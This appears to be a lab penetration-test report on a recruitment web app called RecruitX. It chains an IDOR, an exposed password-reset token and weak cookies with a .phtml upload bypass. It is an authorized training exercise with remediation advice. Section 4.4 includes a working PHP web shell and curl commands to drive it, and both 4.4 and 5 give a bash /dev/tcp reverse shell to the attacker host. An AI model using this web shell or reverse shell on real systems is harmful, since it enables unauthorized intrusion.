# RecruitX Penetration Testing Report

**Target:** RecruitX Recruitment Platform (`recruitx-prod`)
**Target IP:** 10.130.130.153
**Attacker IP:** 10.130.95.33
**Test Type:** Black-box / Grey-box Web Application Penetration Test
**Date:** July 2026
**Tester:** Khothatso

---

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Scope](#2-scope)
3. [Methodology & Timeline](#3-methodology--timeline)
4. [Findings](#4-findings)
   - [4.1 Insecure Direct Object Reference (IDOR) on `profile.php`](#41-insecure-direct-object-reference-idor-on-profilephp)
   - [4.2 Password Reset Token Exposure](#42-password-reset-token-exposure)
   - [4.3 Weak Session Handling](#43-weak-session-handling)
   - [4.4 Arbitrary File Upload Leading to Remote Code Execution](#44-arbitrary-file-upload-leading-to-remote-code-execution)
5. [Full Attack Chain Narrative](#5-full-attack-chain-narrative)
6. [Proof of Compromise (Flag)](#6-proof-of-compromise-flag)
7. [Overall Risk Rating](#7-overall-risk-rating)
8. [Remediation Summary](#8-remediation-summary)

---

## 1. Executive Summary

A black-box penetration test was performed against the RecruitX recruitment platform, hosted at `10.130.130.153` (hostname `recruitx-prod`). The assessment identified a chain of vulnerabilities that, when combined, allowed a completely unauthenticated attacker to achieve full remote code execution on the underlying server and access sensitive operating system files.

The root cause of the compromise was not a single critical bug but a **chain** of individually serious weaknesses:

1. An **Insecure Direct Object Reference (IDOR)** on `profile.php` allowed any user to view any other user's profile — including the Administrator account — simply by changing an `id` parameter in the URL.
2. The password reset flow (`reset.php`) **exposed the reset token directly in the application response/UI** rather than delivering it exclusively via email, allowing the attacker to reset the Administrator's password without any access to their inbox.
3. Once authenticated as the Administrator, the session cookie (`PHPSESSID`) was inspected via browser developer tools, confirming standard but unprotected session-token handling with no additional binding or hardening.
4. The admin-only document upload feature (`admin/upload.php`) enforced file-type restrictions **only on the client side** (an HTML `accept` attribute) and did not properly validate file extensions server-side, allowing a `.phtml` file — an extension many default Apache/PHP configurations execute as PHP — to be uploaded and executed.
5. This **arbitrary file upload** vulnerability was leveraged to upload a PHP web shell, execute arbitrary operating system commands as the `www-data` user, and pivot to a full interactive reverse shell.
6. From the reverse shell, the tester enumerated local accounts via `/etc/passwd` and retrieved a flag file at `/var/www/flag.txt`, confirming complete compromise of the web application and its underlying host.

No single vulnerability in isolation would have been sufficient to fully compromise the host — it was the **combination** of broken access control, insecure credential recovery, and insecure file handling that turned a set of Medium/High findings into a Critical, full-compromise incident. This is reflected in the flag captured at the end of the engagement: `THM{ch41n3d_vulns_4r3_d3v4st4t1ng}`.

**Overall risk rating: Critical.** Immediate remediation of the arbitrary file upload and password reset token exposure issues is strongly recommended, followed by a full access-control review of all `id`-based object references.

---

## 2. Scope

| Item | Detail |
|---|---|
| Application | RecruitX recruitment/job-board web application |
| Target host | `10.130.130.153` (`recruitx-prod`) |
| Attacker host | `10.130.95.33` |
| In-scope surface | `http://10.130.130.153/` and all discovered subpaths (`/admin`, `/api`, `/uploads`, `/includes`, `/config`, `/test`, `/data`) |
| Test type | Unauthenticated black-box assessment, escalating to authenticated admin testing after account takeover |
| Authorization | Authorized engagement against a designated lab/training target |

---

## 3. Methodology & Timeline

The engagement followed a standard web application penetration testing methodology: reconnaissance and enumeration, access-control testing, authentication/session analysis, and exploitation of any resulting vulnerabilities to determine real-world business impact.

| Step | Time (approx.) | Activity |
|---|---|---|
| 1 | 12:29 | Directory and endpoint enumeration with `gobuster`; discovery of the `/api/` endpoint listing |
| 2 | 12:31 – 12:33 | IDOR testing on `profile.php?id=` — confirmed against low-privilege and Administrator accounts |
| 3 | 12:36 | Abused the password reset flow to obtain a live reset token for the Administrator account |
| 4 | 12:39 – 12:41 | Logged in as Administrator; confirmed dashboard access and inspected the session cookie |
| 5 | 12:56 – 13:02 | Identified and bypassed client-side file upload restrictions on `admin/upload.php`; confirmed PHP execution via a `.phtml` payload |
| 6 | 13:05 | Wrote and uploaded a functional PHP web shell |
| 7 | 13:14 | Executed reconnaissance commands (`whoami`, `id`, `hostname`, `uname -a`) through the web shell |
| 8 | 13:27 | Established a full interactive reverse shell via `bash -i` over `/dev/tcp` |
| 9 | 13:17 – 13:30 | Enumerated local user accounts and captured the proof-of-compromise flag |

Each step is documented with an evidence screenshot in [`/evidence`](./evidence), referenced throughout Section 4 and Section 5 below.

---

## 4. Findings

### 4.1 Insecure Direct Object Reference (IDOR) on `profile.php`

**Severity: High** (CVSS v3.1 base estimate: 8.1 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`)

**Description**

The `profile.php` endpoint accepts a numeric `id` parameter (e.g. `profile.php?id=1`) and returns the full profile of the corresponding user — name, email address, and role — with **no server-side check that the requesting user is authorized to view that record**. Any authenticated (and, depending on session requirements, potentially unauthenticated) user can enumerate other users' profiles simply by incrementing or changing the `id` value.

**Steps to Reproduce**

1. As a low-privileged "Test" candidate account, browse to `http://10.130.130.153/profile.php?id=6` — this correctly returns the Test candidate's own profile (name: `Test`, email: `testuser@fake.thm`, role: `candidate`).
   ![IDOR - low-privilege account, id=6](./evidence/03-idor-profile-testuser-id6.png)
2. Change the `id` parameter to `1` and reload: `http://10.130.130.153/profile.php?id=1`.
3. The application returns the **Administrator** account's profile in full: name `Sarah Mitchell`, email `s.mitchell@recruitx.thm`, role `Administrator` — with no authentication or ownership check blocking the request.
   ![IDOR - Administrator account, id=1](./evidence/02-idor-profile-admin-id1.png)

**Impact**

This vulnerability alone discloses personally identifiable information (name, email) and role/privilege data for every user in the system, including administrators. In this engagement it was the **first link in the attack chain**: identifying the Administrator's email address (`s.mitchell@recruitx.thm`) here is what made the subsequent password-reset attack against that specific account possible.

**Remediation**

- Enforce server-side authorization on every object reference: verify that the authenticated session's user ID matches (or is otherwise entitled to) the requested `id` before returning data.
- Consider replacing sequential integer IDs with non-guessable identifiers (UUIDs) for user-facing references, as defense in depth.
- Apply the same authorization check consistently across every endpoint that accepts a user-controlled identifier, not just `profile.php`.

---

### 4.2 Password Reset Token Exposure

**Severity: Critical** (CVSS v3.1 base estimate: 9.8 — `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`)

**Description**

The `reset.php` password reset workflow generates a numeric reset token for the requested account and **displays that token directly in the application's response/UI**, along with a ready-to-use reset link, instead of exclusively delivering it to the account owner's registered email address. This completely defeats the purpose of a password-reset control: possession of an email address associated with an account (already disclosed via the IDOR in 4.1) is sufficient to take over that account, with no access to the victim's actual mailbox required.

**Steps to Reproduce**

1. Having obtained the Administrator's email address (`s.mitchell@recruitx.thm`) via the IDOR in Finding 4.1, submit it to the password reset form at `http://10.130.130.153/reset.php`.
2. The application responds by displaying the reset token (`386687`) and a fully-formed reset URL directly on the page: `/reset.php?token=386687&email=s.mitchell%40recruitx.thm`.
   ![Password reset token exposed in the UI](./evidence/04-password-reset-token-exposed.png)
3. Use the displayed token/URL to set a new password for the Administrator account — no email interception, phishing, or brute-forcing required.

**Impact**

This is the single most damaging finding in the assessment. Combined with the IDOR (which supplies attacker-chosen target email addresses), it allows **full, instant takeover of any account, including the Administrator**, by any unauthenticated party who can reach the application. It was the direct enabler of every subsequent step in this engagement — admin dashboard access, the file upload attack, and ultimately full host compromise.

**Remediation**

- Never return the reset token or a usable reset link in the HTTP response, page content, or client-visible state. Deliver it only through the verified out-of-band channel (the account's registered email).
- Rate-limit and log password reset requests per account and per source IP to detect abuse.
- Expire tokens quickly (e.g. 15 minutes) and invalidate them after first use.
- Consider requiring additional verification (e.g. security questions, MFA) for resets on privileged accounts.

---

### 4.3 Weak Session Handling

**Severity: Medium** (CVSS v3.1 base estimate: 5.4 — `AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:L/A:N`, informational/contributing finding)

**Description**

After authenticating as the Administrator (via the reset-token abuse in 4.2), the application issues a standard PHP session identified by the `PHPSESSID` cookie. Inspection via the browser's Developer Tools → Storage panel confirmed the session cookie is set with `HttpOnly: false`, meaning it is **readable by client-side JavaScript** and therefore vulnerable to theft via any Cross-Site Scripting (XSS) vulnerability elsewhere in the application. No `Secure` flag enforcement or `SameSite` attribute was observed either.

**Steps to Reproduce**

1. Log in as the Administrator (see Finding 4.2) and browse to `http://10.130.130.153/dashboard.php`, which correctly displays "Welcome back, Sarah Mitchell" and role "Administrator".
   ![Admin dashboard access confirmed](./evidence/06-admin-dashboard-access-confirmed.png)
2. Open Firefox Developer Tools → Storage → Cookies for `10.130.130.153` and inspect the `PHPSESSID` cookie's attributes.
3. The cookie value is fully visible and its `HttpOnly` flag is set to `false`, and `SameSite` is empty.
   ![PHPSESSID cookie inspected via DevTools](./evidence/05-session-cookie-phpsessid-devtools.png)

**Impact**

On its own this is a lower-severity, defense-in-depth issue — it does not grant an attacker anything without a co-occurring vulnerability such as XSS or physical/local access to the victim's browser. It is included here because it demonstrates a broader pattern of insufficient hardening in the application's session management and would meaningfully raise the impact of any future XSS finding by allowing straightforward session hijacking.

**Remediation**

- Set the `HttpOnly` flag on all session cookies to prevent client-side script access.
- Set the `Secure` flag (once the application is served over HTTPS) and a `SameSite=Strict` or `Lax` attribute.
- Regenerate the session ID on privilege change (e.g. immediately after a password reset or login) to prevent session fixation.

---

### 4.4 Arbitrary File Upload Leading to Remote Code Execution

**Severity: Critical** (CVSS v3.1 base estimate: 10.0 — `AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H`)

**Description**

The admin-only "Upload Company Documents" feature (`admin/upload.php`) is intended to accept PDF, DOCX, JPG, and PNG files only. Inspection of the page's HTML confirmed this restriction is implemented as a **client-side-only** `accept=".pdf,.docx,.jpg,.png"` attribute on the file `<input>` element — trivially bypassed by selecting "all files" in the browser's file picker or by scripting the upload directly. Critically, the **server-side handler does not adequately validate or block dangerous executable extensions**, and the uploads directory (`/uploads/documents/`) is both writable and directly web-accessible with script execution enabled.

The tester specifically used the `.phtml` extension, which many default Apache + PHP configurations register as PHP-executable — the same as `.php` — but which is commonly omitted from naive upload blocklists that only check for `.php`.

**Steps to Reproduce**

1. As the compromised Administrator account, browse to `http://10.130.130.153/admin/upload.php` and inspect the upload form via DevTools. The file input is restricted only by the client-side `accept` attribute; no equivalent restriction is visible in the server response.
   ![Client-side-only upload restriction](./evidence/07-upload-form-client-side-restrictions.png)
2. Create a minimal, benign PHP test payload on the attacker box: `echo '<?php echo "PHP is executing"; ?>' > test.phtml`.
   ![Creation of the .phtml test payload](./evidence/08-phtml-payload-creation.png)
3. Upload `test.phtml` through the admin upload form (bypassing the client-side extension filter). The application accepts it and confirms: *"File uploaded successfully: /uploads/documents/test.phtml"*.
   ![.phtml file uploaded successfully](./evidence/09-phtml-upload-success.png)
4. Browse directly to `http://10.130.130.153/uploads/documents/test.phtml`. The page renders **"PHP is executing"**, confirming the server executes `.phtml` files as PHP and that the upload directory permits script execution — full Remote Code Execution is now possible.
   ![.phtml execution confirmed](./evidence/10-phtml-code-execution-confirmed.png)
5. Replace the payload with a functional web shell, `shell.phtml`:
   ```php
   <?php
   if(isset($_GET['cmd'])) {
       echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>";
   }
   ?>
   ```
   ![Web shell creation](./evidence/11-web-shell-creation.png)
6. Upload `shell.phtml` via the same admin upload flow and confirm command execution:
   ```
   curl http://10.130.130.153/uploads/documents/shell.phtml?cmd=whoami   → www-data
   curl http://10.130.130.153/uploads/documents/shell.phtml?cmd=id      → uid=33(www-data) gid=33(www-data) groups=33(www-data)
   curl http://10.130.130.153/uploads/documents/shell.phtml?cmd=hostname → recruitx-prod
   curl http://10.130.130.153/uploads/documents/shell.phtml?cmd=uname+-a → Linux recruitx-prod 6.8.0-1017-aws #18-Ubuntu SMP ...
   ```
   ![RCE confirmed via web shell command execution](./evidence/12-rce-command-execution.png)
7. Escalate from one-shot command execution to a full interactive shell by starting a listener on the attacker box and triggering a reverse shell through the web shell:
   ```
   # Attacker box:
   nc -lvnp 4444

   # Triggered via the web shell:
   curl "http://10.130.130.153/uploads/documents/shell.phtml?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/10.130.95.33/4444+0>%261'"
   ```
   This yields an interactive `www-data` shell at `/var/www/recruitx/uploads/documents`.
   ![Interactive reverse shell obtained](./evidence/13-reverse-shell-obtained.png)

**Impact**

This is the most severe finding of the engagement. It converts admin-panel access into full, interactive operating-system-level code execution as the web server user (`www-data`), from which the attacker can read application source and configuration, pivot to other local services, and access any file readable by the web server — as demonstrated in Section 5 and Section 6 below. Combined with Findings 4.1 and 4.2, this represents a complete, unauthenticated-to-root-adjacent compromise path.

**Remediation**

- Validate uploaded file types **server-side** using content inspection (magic-byte/MIME sniffing), never filename extension alone, and never trust client-supplied `Content-Type` headers.
- Maintain an explicit allowlist of safe extensions and reject everything else, rather than trying to blocklist dangerous ones (blocklists routinely miss variants such as `.phtml`, `.php5`, `.phar`, `.pht`).
- Store uploaded files outside the webroot, or in a location where the web server is configured to **never execute scripts** (e.g. via `php_admin_flag engine off` or equivalent per-directory configuration, and by disabling execute permissions).
- Rename uploaded files to a randomly generated name with no user-controlled extension, and serve them only through a controlled download handler rather than directly from the web root.
- Apply the principle of least privilege to the `www-data` account and restrict `shell_exec`/`exec`/similar dangerous PHP functions in `php.ini` (`disable_functions`) where the application does not require them.

---

## 5. Full Attack Chain Narrative

No single finding above was, by itself, sufficient to fully compromise `recruitx-prod`. The real-world severity of this engagement comes from how cleanly each individual weakness fed the next:

1. **Reconnaissance.** `gobuster` directory enumeration against `http://10.130.130.153` surfaced `/uploads`, `/data` (403 — access denied but existence confirmed), `/admin`, `/test`, `/includes`, `/api`, and `/config`. A follow-up request to `/api/` returned a JSON endpoint listing: `/api/user`, `/api/jobs`, `/api/applications` — mapping out the application's attack surface before any exploitation began.
   ![Recon: gobuster + API endpoint discovery](./evidence/01-recon-gobuster-and-api-enumeration.png)

2. **Broken access control (IDOR).** Testing `profile.php?id=` with different values showed the endpoint returns *any* user's profile with no ownership check. `id=6` returned the tester's own low-privilege "Test" account; `id=1` returned the Administrator, Sarah Mitchell, along with her email address `s.mitchell@recruitx.thm` — the key piece of information needed for the next step.

3. **Account takeover via password reset.** Submitting that email address to the password reset flow (`reset.php`) caused the application to display the reset token (`386687`) and a working reset link directly on the page, rather than emailing it privately. The tester used this token to set a new password for the Administrator account — full account takeover, with zero access to Sarah Mitchell's actual inbox.

4. **Confirmed admin access.** Logging in with the new credentials landed on `dashboard.php`, which greeted "Welcome back, Sarah Mitchell" with role "Administrator" and an admin-only navigation menu. Inspecting the session cookie in DevTools additionally confirmed the `PHPSESSID` was set without `HttpOnly`/`SameSite` protections — a secondary hardening gap layered on top of the account takeover.

5. **Arbitrary file upload → code execution.** With admin access secured, the tester reached `admin/upload.php`, a document upload feature intended only for PDF/DOCX/image files. The restriction was implemented purely client-side. A benign `.phtml` payload (`<?php echo "PHP is executing"; ?>`) uploaded and browsed to directly confirmed the server executes `.phtml` as PHP inside the public, writable `/uploads/documents/` directory.

6. **Web shell and command execution.** The tester replaced the test payload with a working web shell (`shell.phtml`) accepting a `cmd` GET parameter and executing it via `shell_exec()`. Requests through this shell confirmed code execution as `www-data` on host `recruitx-prod` (Linux 6.8.0-1017-aws, Ubuntu).

7. **Reverse shell.** To move beyond one-off HTTP-triggered commands, the tester started a `netcat` listener (`nc -lvnp 4444`) on the attacker box and triggered a reverse shell payload through the web shell: `bash -c 'bash -i >& /dev/tcp/10.130.95.33/4444 0>&1'`. This produced a fully interactive `www-data` shell.

8. **Post-exploitation.** From the interactive shell, the tester read `/etc/passwd` (filtered to exclude no-login system accounts) and enumerated real, shell-capable accounts on the box: `root`, `ubuntu`, `mysql`, and a notable `qa` account (uid 1001) with `/bin/bash` as its shell — a candidate for further privilege escalation in a follow-on engagement.

9. **Proof of compromise.** Finally, the tester read `/var/www/flag.txt`, retrieving `THM{ch41n3d_vulns_4r3_d3v4st4t1ng}` — closing out the engagement with definitive proof of full compromise achieved purely by chaining access-control, authentication, and file-handling weaknesses together.

---

## 6. Proof of Compromise (Flag)

Retrieved from `/var/www/flag.txt` via the established reverse shell:

```
THM{ch41n3d_vulns_4r3_d3v4st4t1ng}
```

![Flag captured](./evidence/15-flag-capture.png)

Supporting evidence of the OS-level enumeration that preceded flag capture:

![/etc/passwd enumeration](./evidence/14-etc-passwd-enumeration.png)

---

## 7. Overall Risk Rating

| Finding | Severity | CVSS v3.1 (est.) |
|---|---|---|
| 4.1 IDOR on `profile.php` | High | 8.1 |
| 4.2 Password Reset Token Exposure | Critical | 9.8 |
| 4.3 Weak Session Handling | Medium | 5.4 |
| 4.4 Arbitrary File Upload → RCE | Critical | 10.0 |
| **Chained impact (full compromise)** | **Critical** | **10.0** |

The application should be considered **fully compromised** in its current state. No sensitive operation should be assumed safe until the findings above — particularly 4.2 and 4.4 — are remediated.

---

## 8. Remediation Summary

Priority order for remediation:

1. **Immediately** fix the password reset flow (4.2) so tokens are never exposed in the response/UI — this single fix breaks the easiest link in the chain.
2. **Immediately** fix file upload handling (4.4): server-side content validation, extension allowlisting, and removing script execution from the uploads directory.
3. **High priority:** add server-side ownership/authorization checks to `profile.php` and any other endpoint accepting a user-controlled `id` (4.1).
4. **Medium priority:** harden session cookie attributes (`HttpOnly`, `Secure`, `SameSite`) and regenerate session IDs on authentication events (4.3).
5. Following remediation, re-test the full attack chain end-to-end to confirm each link has been independently broken, not just the entry point.

---

*This report documents an authorized penetration test performed for training/assessment purposes. All screenshots referenced above are stored in [`/evidence`](./evidence) in chronological order matching the attack chain narrative.*
